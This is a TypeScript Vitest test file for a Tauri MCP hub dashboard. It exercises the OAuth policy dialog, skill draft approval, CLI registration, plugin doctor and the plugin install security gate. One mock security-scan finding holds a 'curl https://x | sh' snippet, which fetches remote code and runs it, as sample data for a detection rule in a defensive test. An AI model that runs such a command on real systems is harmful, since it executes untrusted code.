import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import type {
  AgyStatusSummary,
  DashboardSnapshot,
  PluginDoctorReport,
  PluginInstallPreview,
  PluginUpdatePreview,
  SecurityScanReport,
  SkillDraftRecord,
} from "../types";

const invokeMock = vi.fn();
const writeTextMock = vi.fn().mockResolvedValue(undefined);
const openDialogMock = vi.fn().mockResolvedValue(null);

vi.mock("@tauri-apps/api/core", () => ({
  invoke: (...args: unknown[]) => invokeMock(...args),
}));

vi.mock("@tauri-apps/plugin-clipboard-manager", () => ({
  writeText: (...args: unknown[]) => writeTextMock(...args),
}));

vi.mock("@tauri-apps/plugin-dialog", () => ({
  open: (...args: unknown[]) => openDialogMock(...args),
}));

import {
  initBridgeView,
  hasCustomOAuthPolicy,
  parsePolicyListInput,
  renderBridgeView,
} from "../views/bridge";
import {
  initAutomationsView,
  refreshAgyStatus,
  renderAgyStatusStrip,
} from "../views/automations";
import {
  closeDiagnosticsDrawer,
  initPluginsView,
  refreshSkillDrafts,
  renderPluginsView,
  runPluginDoctorUi,
  runPluginUpdatePreviewUi,
  runSecurityScanUi,
} from "../views/plugins";

function patchDialog(dialog: HTMLDialogElement): void {
  const d = dialog as HTMLDialogElement & {
    getAnimations?: () => Animation[];
    _open?: boolean;
  };
  if (!d.getAnimations) {
    d.getAnimations = () => [];
  }
  d.showModal = () => {
    d.setAttribute("open", "");
  };
  d.close = (returnValue?: string) => {
    if (returnValue !== undefined) d.returnValue = returnValue;
    d.removeAttribute("open");
    d.dispatchEvent(new Event("close"));
  };
}

function ensureEl(tag: string, id: string, parent: HTMLElement): HTMLElement {
  const existing = document.getElementById(id);
  if (existing) return existing;
  const node = document.createElement(tag);
  node.id = id;
  if (tag === "dialog") {
    patchDialog(node as HTMLDialogElement);
  }
  parent.appendChild(node);
  return node;
}

function setupWave2Dom(): void {
  document.body.innerHTML = `
    <div id="toast-region"></div>
    <div id="toast-stack"></div>

    <div id="oauth-clients-panel">
      <button id="btn-revoke-all-oauth" type="button"></button>
      <input id="oauth-search" type="search" />
      <table><tbody id="oauth-clients-body"></tbody></table>
    </div>

    <dialog id="oauth-policy-dialog">
      <form id="oauth-policy-form">
        <p id="oauth-policy-client-meta"></p>
        <input id="oauth-policy-readonly" type="checkbox" />
        <input id="oauth-policy-workspaces" type="text" />
        <textarea id="oauth-policy-allowlist"></textarea>
        <textarea id="oauth-policy-denylist"></textarea>
        <button id="btn-reset-oauth-policy" type="button">Reset Defaults</button>
        <button id="btn-cancel-oauth-policy" type="button">Cancel</button>
        <button id="btn-save-oauth-policy" type="submit">Save Policy</button>
      </form>
    </dialog>

    <div id="agy-cli-strip">
      <span id="agy-cli-status-pill" class="badge badge-muted">CLI: Idle</span>
      <span id="agy-cli-version-text">agy</span>
      <span id="agy-cli-mcp-pill" class="badge badge-muted">MCP: Unknown</span>
      <button id="btn-check-agy-status" type="button">Check CLI</button>
      <button id="btn-register-agy-mcp" type="button" disabled>Register Airlock MCP</button>
    </div>

    <div id="plugins-panel">
      <button id="btn-scan-plugins-security" type="button">Security Scan</button>
      <button id="btn-run-plugin-doctor" type="button">Plugin Doctor</button>
      <div id="bundled-packs-strip" hidden></div>
      <div id="plugin-diagnostics-drawer" hidden></div>
      <table><tbody id="plugins-body"></tbody></table>
    </div>

    <div id="skills-panel">
      <div id="skills-grid"></div>
      <div id="skill-drafts-section" hidden>
        <span id="skill-drafts-count">0</span>
        <button id="btn-refresh-skill-drafts" type="button">Refresh</button>
        <div id="skill-drafts-list"></div>
      </div>
    </div>

    <dialog id="install-plugin-dialog">
      <div id="plugin-step-1">
        <button id="btn-plg-src-local" type="button"></button>
        <button id="btn-plg-src-git" type="button"></button>
        <div id="plugin-local-group"><input id="plugin-local-path" type="text" /></div>
        <div id="plugin-git-group" hidden><input id="plugin-git-url" type="text" /></div>
        <input id="plugin-subdir" type="text" />
      </div>
      <div id="plugin-step-2" hidden>
        <div id="plugin-prev-meta"></div>
        <ul id="plugin-prev-warnings"></ul>
        <div id="plugin-prev-security-scan" hidden></div>
        <ul id="plugin-prev-assets"></ul>
        <div id="plugin-prev-selective" hidden></div>
        <div id="plugin-prev-secrets-wrap" hidden><div id="plugin-prev-secrets-inputs"></div></div>
        <input id="plugin-enable-immediately" type="checkbox" checked />
        <div id="plugin-auto-sync-wrap" hidden><input id="plugin-auto-sync-runtime" type="checkbox" checked /></div>
      </div>
      <button id="btn-plg-back" type="button" hidden>Back</button>
      <button id="btn-plg-cancel" type="button">Cancel</button>
      <button id="btn-plg-inspect" type="button">Inspect</button>
      <button id="btn-plg-confirm" type="button" hidden>Trust &amp; Install</button>
    </dialog>
  `;

  patchDialog(document.getElementById("oauth-policy-dialog") as HTMLDialogElement);
  patchDialog(document.getElementById("install-plugin-dialog") as HTMLDialogElement);

  const root = document.body;
  const dialogIds = [
    "plugin-secrets-dialog",
    "plugin-extras-dialog",
    "skill-detail-dialog",
    "create-skill-dialog",
  ];
  const formIds = ["plugin-extras-form", "plugin-secrets-form", "create-skill-form"];
  const inputIds = [
    "server-port-input",
    "cf-named-token",
    "cf-named-url",
    "webmcp-promote-input",
    "webmcp-poll-input",
    "webmcp-rpc-timeout-input",
    "webmcp-max-chars-input",
    "command-allowlist-input",
    "traffic-filter-input",
    "sim-args-input",
    "new-skill-name",
    "new-skill-desc",
    "new-skill-body",
    "skills-external-dirs",
    "toggle-close-to-tray",
    "toggle-sensitive-guard",
    "toggle-webmcp-sse",
    "toggle-webmcp-expose-skills",
    "toggle-webmcp-session-harness",
    "toggle-webmcp-auto-verify-edit",
    "toggle-webmcp-auto-handoff",
    "toggle-webmcp-allow-image",
    "chk-require-ws-skill-trust",
  ];
  const selectIds = [
    "tunnel-provider-select",
    "idle-timeout-select",
    "command-policy-select",
    "mcp-preset-select",
    "webmcp-profile-select",
    "webmcp-mode-select",
    "webmcp-surface-select",
    "traffic-status-filter",
    "sim-tool-select",
  ];
  const miscIds = [
    "mcp-auth-token",
    "public-tunnel-url",
    "btn-toggle-secrets",
    "cf-named-fields",
    "http-traffic-body",
    "traffic-count-label",
    "tunnel-logs-pre",
    "local-mcp-url",
    "bridge-webmcp-profile-badge",
    "btn-toggle-server",
    "btn-toggle-tunnel",
    "command-allowlist-box",
    "btn-apply-port",
    "btn-save-cf-named",
    "btn-clear-cf-named",
    "btn-clear-tunnel-logs",
    "btn-rotate-token",
    "btn-save-command-allowlist",
    "btn-copy-antigravity-handoff",
    "btn-save-webmcp",
    "btn-reset-command-allowlist",
    "btn-copy-mcp-url",
    "btn-copy-preset",
    "btn-self-diag",
    "btn-clear-traffic",
    "btn-clear-finished-jobs",
    "jobs-body",
    "lsp-servers-list",
    "mcp-hub-body",
    "btn-stop-all-lsp",
    "btn-add-mcp",
    "btn-run-sim",
    "sim-output",
    "btn-copy-sim-rpc",
    "btn-install-plugin",
    "btn-browse-plugin-dir",
    "btn-cancel-plugin-secrets",
    "btn-cancel-plugin-extras",
    "btn-apply-plugin-extras",
    "btn-close-skill-detail",
    "btn-rescan-skills",
    "btn-save-skill-settings",
    "btn-trust-ws-skills",
    "btn-new-skill",
    "btn-cancel-create-skill",
    "plugin-prev-meta",
    "plugin-prev-warnings",
    "plugin-prev-assets",
    "plugin-prev-secrets-wrap",
    "plugin-prev-secrets-inputs",
    "plugin-secrets-meta",
    "plugin-secrets-fields",
    "plugin-extras-est",
    "plugin-extras-meta",
    "plugin-extras-disk-summary",
    "plugin-extras-list",
    "skill-detail-title",
    "skill-detail-meta",
    "skill-detail-resources",
    "skill-detail-md",
  ];

  for (const id of dialogIds) ensureEl("dialog", id, root);
  for (const id of formIds) ensureEl("form", id, root);
  for (const id of inputIds) {
    const tag = id.endsWith("-input") || id.endsWith("-dirs") || id === "new-skill-body" ? "textarea" : "input";
    const el = ensureEl(tag, id, root) as HTMLInputElement;
    if (id.startsWith("toggle-") || id.startsWith("chk-")) el.type = "checkbox";
  }
  for (const id of selectIds) ensureEl("select", id, root);
  for (const id of miscIds) {
    const tag = id.endsWith("-body") ? "tbody" : id.startsWith("btn-") ? "button" : "div";
    ensureEl(tag, id, root);
  }
}

function makeSnapshot(overrides: Partial<DashboardSnapshot> = {}): DashboardSnapshot {
  return {
    workspace_root: "D:/tauri-mcp-hub",
    default_workspace_id: "ws_1",
    workspaces: [
      {
        id: "ws_1",
        alias: "main",
        path: "D:/tauri-mcp-hub",
        enabled: true,
        is_default: true,
        guardrail_override: null,
        effective_guardrail: "safe_edit",
        allow_sensitive_override: false,
        pinned: false,
        exists: true,
      },
    ],
    builtin_tools_count: 13,
    server_running: true,
    server_port: 9494,
    auth_token: "tok_test_1234",
    tunnel_running: false,
    tunnel_url: null,
    tunnel_status: "Stopped",
    tunnel_provider: "cloudflare",
    idle_timeout_mins: 30,
    close_to_tray: true,
    allow_sensitive_reads: false,
    guardrail_mode: "safe_edit",
    command_execution_policy: "guarded",
    command_allowlist: ["git status"],
    recent_workspaces: [],
    pinned_workspaces: [],
    git_branch: "main",
    has_cloudflare_token: false,
    cloudflare_public_url: "",
    tunnel_logs: [],
    agent_running: false,
    agent_provider: "gemini",
    openai_base_url: "",
    openai_model: "",
    anthropic_model: "",
    auto_inject_project_rules: true,
    gemini_model: "gemini-2.5-flash",
    gemini_thinking_mode: "auto",
    agent_max_steps: 12,
    agent_turn_timeout_secs: 180,
    stream_idle_timeout_secs: 45,
    pending_checkpoint: null,
    has_api_key: false,
    has_gemini_api_key: false,
    has_openai_api_key: false,
    has_anthropic_api_key: false,
    metrics: { tokens_saved_total: 100, turns_saved_total: 2, tool_calls_total: 5 },
    audit_logs: [],
    http_traffic: [],
    oauth_clients: [
      {
        client_id: "cli_1234567890abcdef",
        client_name: "Claude Web",
        trusted: true,
        redirect_uris: ["https://claude.ai/api/mcp/auth_callback"],
        active_access_tokens: 1,
        active_refresh_tokens: 0,
        created_at_epoch: 1700000000,
        last_used_epoch: 1700000100,
        policy: {
          force_read_only: false,
          allowed_workspaces: [],
          tool_allowlist: [],
          tool_denylist: [],
        },
      },
    ],
    pending_oauth_requests: [],
    pending_tool_approvals: [],
    pending_elicitations: [],
    background_jobs: [],
    downstream_mcps: [],
    aggregated_tools_count: 0,
    skills: [],
    plugins: [
      {
        id: "plg_git",
        name: "git-pack",
        version: "0.1.0",
        description: "Sample git plugin",
        source: "git:https://example.com/plugin.git",
        install_dir: "D:/plugins/plg_git",
        enabled: true,
        trusted: true,
        manifest_sha256: "abc",
        mcp_servers_count: 1,
        skills_count: 1,
        required_secrets: [],
        missing_secrets: [],
        configured_secrets: [],
        installed_at: "2026-12-14",
        last_scan_severity: "high",
      },
    ],
    webmcp_default_profile: "compact",
    webmcp_execution_mode: "chat",
    webmcp_rpc_timeout_secs: 32,
    webmcp_auto_promote_secs: 18,
    webmcp_poll_wait_secs: 22,
    webmcp_max_output_chars: 6000,
    webmcp_sse_keepalive: true,
    webmcp_allow_write_delegation: false,
    webmcp_expose_skills: true,
    webmcp_session_harness: true,
    webmcp_auto_verify_on_edit: false,
    webmcp_auto_handoff_dir: false,
    webmcp_allow_image_content: false,
    ...overrides,
  };
}

describe("Wave 2 Rewired Features", () => {
  beforeEach(() => {
    invokeMock.mockReset();
    writeTextMock.mockReset();
    setupWave2Dom();
  });

  afterEach(() => {
    closeDiagnosticsDrawer();
  });

  it("parses OAuth policy lists cleanly and submits update_oauth_client_policy via Policy dialog", async () => {
    expect(parsePolicyListInput("main, api\nmain\n  docs  ")).toEqual(["main", "api", "docs"]);
    expect(
      hasCustomOAuthPolicy({
        force_read_only: false,
        allowed_workspaces: [],
        tool_allowlist: [],
        tool_denylist: [],
      })
    ).toBe(false);
    expect(
      hasCustomOAuthPolicy({
        force_read_only: true,
        allowed_workspaces: [],
        tool_allowlist: [],
        tool_denylist: [],
      })
    ).toBe(true);

    let snap = makeSnapshot();
    const onSnapshot = vi.fn((next: DashboardSnapshot) => {
      snap = next;
    });
    invokeMock.mockImplementation(async (cmd: string) => {
      if (cmd === "update_oauth_client_policy") {
        return makeSnapshot({
          oauth_clients: [
            {
              ...snap.oauth_clients[0],
              policy: {
                force_read_only: true,
                allowed_workspaces: ["main"],
                tool_allowlist: ["batch_inspect"],
                tool_denylist: ["run_command"],
              },
            },
          ],
        });
      }
      return snap;
    });

    initBridgeView(
      () => snap,
      onSnapshot,
      async () => {}
    );
    renderBridgeView(snap, onSnapshot);

    const policyBtn = document.querySelector<HTMLButtonElement>(".oauth-policy-btn");
    expect(policyBtn?.textContent).toBe("Policy");
    policyBtn?.click();

    const dialog = document.getElementById("oauth-policy-dialog") as HTMLDialogElement;
    expect(dialog.hasAttribute("open")).toBe(true);

    (document.getElementById("oauth-policy-readonly") as HTMLInputElement).checked = true;
    (document.getElementById("oauth-policy-workspaces") as HTMLInputElement).value = "main, main";
    (document.getElementById("oauth-policy-allowlist") as HTMLTextAreaElement).value =
      "batch_inspect";
    (document.getElementById("oauth-policy-denylist") as HTMLTextAreaElement).value = "run_command";

    document
      .getElementById("oauth-policy-form")
      ?.dispatchEvent(new Event("submit", { cancelable: true }));

    await vi.waitFor(() => {
      expect(invokeMock).toHaveBeenCalledWith("update_oauth_client_policy", {
        clientId: "cli_1234567890abcdef",
        policy: {
          force_read_only: true,
          allowed_workspaces: ["main"],
          tool_allowlist: ["batch_inspect"],
          tool_denylist: ["run_command"],
        },
      });
      expect(onSnapshot).toHaveBeenCalledTimes(1);
    });

    expect(dialog.hasAttribute("open")).toBe(false);
    renderBridgeView(snap, onSnapshot);
    expect(document.querySelector(".oauth-scope-pill")?.textContent).toBe("READ-ONLY");
  });

  it("renders Staged Skill Drafts, blocks critical approve, and invokes approve/reject", async () => {
    const drafts: SkillDraftRecord[] = [
      {
        id: "drf_1",
        workspace_id: "ws_1",
        slug: "safe-deploy",
        title: "Safe Deploy Workflow",
        source_memory_ids: ["mem_1", "mem_2"],
        verification_ids: ["ver_1"],
        content_hash: "hash1",
        scan_severity: "info",
        scan_report_json: null,
        status: "pending",
        created_at: "2026-12-14",
        updated_at: "2026-12-14",
      },
      {
        id: "drf_2",
        workspace_id: "ws_1",
        slug: "unsafe-draft",
        title: "Unsafe Draft",
        source_memory_ids: [],
        verification_ids: [],
        content_hash: "hash2",
        scan_severity: "critical",
        scan_report_json: null,
        status: "quarantined",
        created_at: "2026-12-14",
        updated_at: "2026-12-14",
      },
    ];

    const onSnapshot = vi.fn();
    invokeMock.mockImplementation(async (cmd: string) => {
      if (cmd === "list_skill_drafts") return drafts;
      if (cmd === "approve_skill_draft") return ".airlock/skills/safe-deploy/SKILL.md";
      if (cmd === "get_dashboard_state") return makeSnapshot();
      if (cmd === "reject_skill_draft") return { ...drafts[1], status: "rejected" };
      return [];
    });

    await refreshSkillDrafts(onSnapshot);

    const section = document.getElementById("skill-drafts-section")!;
    expect(section.hidden).toBe(false);
    expect(document.getElementById("skill-drafts-count")?.textContent).toBe("2");

    const cards = document.querySelectorAll<HTMLElement>(".skill-draft-card");
    expect(cards.length).toBe(2);

    const quarantinedApproveBtn = cards[1].querySelector<HTMLButtonElement>("button.btn-primary")!;
    expect(quarantinedApproveBtn.disabled).toBe(true);

    const approveWsBtn = cards[0].querySelector<HTMLButtonElement>("button.btn-primary")!;
    approveWsBtn.click();

    await vi.waitFor(() => {
      expect(invokeMock).toHaveBeenCalledWith("approve_skill_draft", {
        id: "drf_1",
        targetScope: "workspace",
      });
    });

    const rejectBtn = Array.from(cards[1].querySelectorAll("button")).find(
      (b) => b.textContent === "Reject"
    )!;
    rejectBtn.click();

    await vi.waitFor(() => {
      expect(invokeMock).toHaveBeenCalledWith("reject_skill_draft", { id: "drf_2" });
    });
  });

  it("refreshes Antigravity CLI status and triggers register_airlock_mcp_in_agy", async () => {
    const snap = makeSnapshot();
    const agyReady: AgyStatusSummary = {
      installed: true,
      binary_path: "C:/Tools/agy.exe",
      version: "1.5.2",
      usage_text: null,
      airlock_mcp_registered: false,
      error: null,
    };
    const agyRegistered: AgyStatusSummary = {
      ...agyReady,
      airlock_mcp_registered: true,
    };

    let registered = false;
    invokeMock.mockImplementation(async (cmd: string) => {
      if (cmd === "get_agy_status") return registered ? agyRegistered : agyReady;
      if (cmd === "register_airlock_mcp_in_agy") {
        registered = true;
        return "Airlock MCP registered cleanly.";
      }
      return [];
    });

    initAutomationsView(() => snap, vi.fn());
    renderAgyStatusStrip(agyReady);
    expect(document.getElementById("agy-cli-status-pill")?.textContent).toBe("CLI Ready");

    const loaded = await refreshAgyStatus(false);
    expect(loaded?.version).toBe("1.5.2");
    expect((document.getElementById("btn-register-agy-mcp") as HTMLButtonElement).disabled).toBe(
      false
    );

    document.getElementById("btn-register-agy-mcp")?.click();
    await vi.waitFor(() => {
      expect(invokeMock).toHaveBeenCalledWith("register_airlock_mcp_in_agy");
      expect(document.getElementById("agy-cli-mcp-pill")?.textContent).toBe(
        "Airlock MCP Registered"
      );
    });
  });

  it("runs Plugin Doctor, Security Scan, Update Preview cleanup, and enforces Install Security Gate", async () => {
    const snap = makeSnapshot();
    const onSnapshot = vi.fn();

    const scanReport: SecurityScanReport = {
      target_id: "test-plugin",
      scanned_files: 4,
      max_severity: "critical",
      findings: [
        {
          rule_id: "SH-001",
          severity: "critical",
          rel_path: "install.sh",
          line: 2,
          summary: "curl pipe sh",
          snippet: "curl https://x | sh",
        },
      ],
      content_hash: "sha256-111",
      scanned_at: "2026-12-14T12:00:00Z",
    };

    const preview: PluginInstallPreview = {
      staging_id: "stg_install_1",
      source_type: "local",
      location: "D:/plugins/test-plugin",
      subdir: null,
      manifest: { name: "test-plugin", version: "1.0.0", description: "desc", tags: [] },
      manifest_sha256: "abcdef1234567890",
      mcp_servers: [
        {
          server_key: "srv1",
          transport: "stdio",
          command: "python",
          args: ["srv.py"],
          url: "",
          env_keys: [],
          header_keys: [],
          secret_placeholders: [],
        },
      ],
      skills: [
        {
          name: "sk1",
          description: "Skill 1",
          scope: "plugin",
          source_label: "test-plugin",
          plugin_id: null,
          enabled: true,
          dir_path: "",
          resource_files: [],
          allowed_tools: [],
          catalog_tokens_est: 20,
          body_tokens_est: 50,
          parse_error: null,
        },
      ],
      required_secrets: [],
      warnings: [],
      security_scan: scanReport,
    };

    const doctorReport: PluginDoctorReport = {
      checked_plugins: 1,
      healthy_plugins: 0,
      issues: [
        {
          plugin_id: "plg_git",
          category: "security_scan",
          severity: "high",
          path: "mcp.json",
          message: "Unpinned npx",
        },
      ],
      checked_at: "2026-12-14 15:00:00",
    };

    const updatePreview: PluginUpdatePreview = {
      plugin_id: "plg_git",
      staging_id: "stg_upd_99",
      current_version: "0.1.0",
      next_version: "0.2.0",
      current_ref: "1111111",
      next_ref: "2222222",
      added_files: ["README.md"],
      modified_files: [],
      removed_files: [],
      security_scan: null,
      warnings: [],
    };

    invokeMock.mockImplementation(async (cmd: string) => {
      if (cmd === "list_bundled_plugins") return [];
      if (cmd === "list_skill_drafts") return [];
      if (cmd === "get_plugin_disk_usage") {
        return { runtime_bytes: 0, cache_bytes: 0, total_bytes: 0 };
      }
      if (cmd === "inspect_plugin_source") return preview;
      if (cmd === "confirm_install_plugin") return snap;
      if (cmd === "run_plugin_doctor") return doctorReport;
      if (cmd === "scan_plugin_or_skills") return [scanReport];
      if (cmd === "update_plugin_preview") return updatePreview;
      if (cmd === "cancel_plugin_staging") return null;
      return snap;
    });

    initPluginsView(() => snap, onSnapshot);
    renderPluginsView(snap, onSnapshot);

    // Overflow Check Updates renders Update Preview & Close triggers cancel_plugin_staging
    await runPluginUpdatePreviewUi("plg_git");
    const drawer = document.getElementById("plugin-diagnostics-drawer")!;
    expect(drawer.hidden).toBe(false);
    expect(drawer.textContent).toContain("Update Preview: plg_git");
    const closeUpdBtn = Array.from(drawer.querySelectorAll("button")).find(
      (b) => b.textContent === "Close"
    )!;
    closeUpdBtn.click();
    expect(drawer.hidden).toBe(true);
    expect(invokeMock).toHaveBeenCalledWith("cancel_plugin_staging", { stagingId: "stg_upd_99" });

    // Plugin Doctor & Security Scan render inside diagnostics drawer
    await runPluginDoctorUi("plg_git", () => snap);
    expect(drawer.hidden).toBe(false);
    expect(drawer.textContent).toContain("Plugin Doctor");

    await runSecurityScanUi(null);
    expect(drawer.textContent).toContain("Security Scan Results");

    // Step 2 install blocks critical until override checked, then sends selective fields
    (document.getElementById("plugin-local-path") as HTMLInputElement).value =
      "D:/plugins/test-plugin";
    document.getElementById("btn-plg-inspect")?.click();

    await vi.waitFor(() => {
      expect(document.getElementById("plugin-step-2")?.hidden).toBe(false);
    });

    const confirmBtn = document.getElementById("btn-plg-confirm") as HTMLButtonElement;
    expect(confirmBtn.disabled).toBe(true);

    const overrideChk = document.querySelector<HTMLInputElement>(
      'input[data-security-override="critical"]'
    )!;
    overrideChk.checked = true;
    overrideChk.dispatchEvent(new Event("change"));
    expect(confirmBtn.disabled).toBe(false);

    confirmBtn.click();
    await vi.waitFor(() => {
      expect(invokeMock).toHaveBeenCalledWith(
        "confirm_install_plugin",
        expect.objectContaining({
          stagingId: "stg_install_1",
          selectedSkills: ["sk1"],
          selectedMcpServers: ["srv1"],
          allowCriticalOverride: true,
        })
      );
    });
  });
});
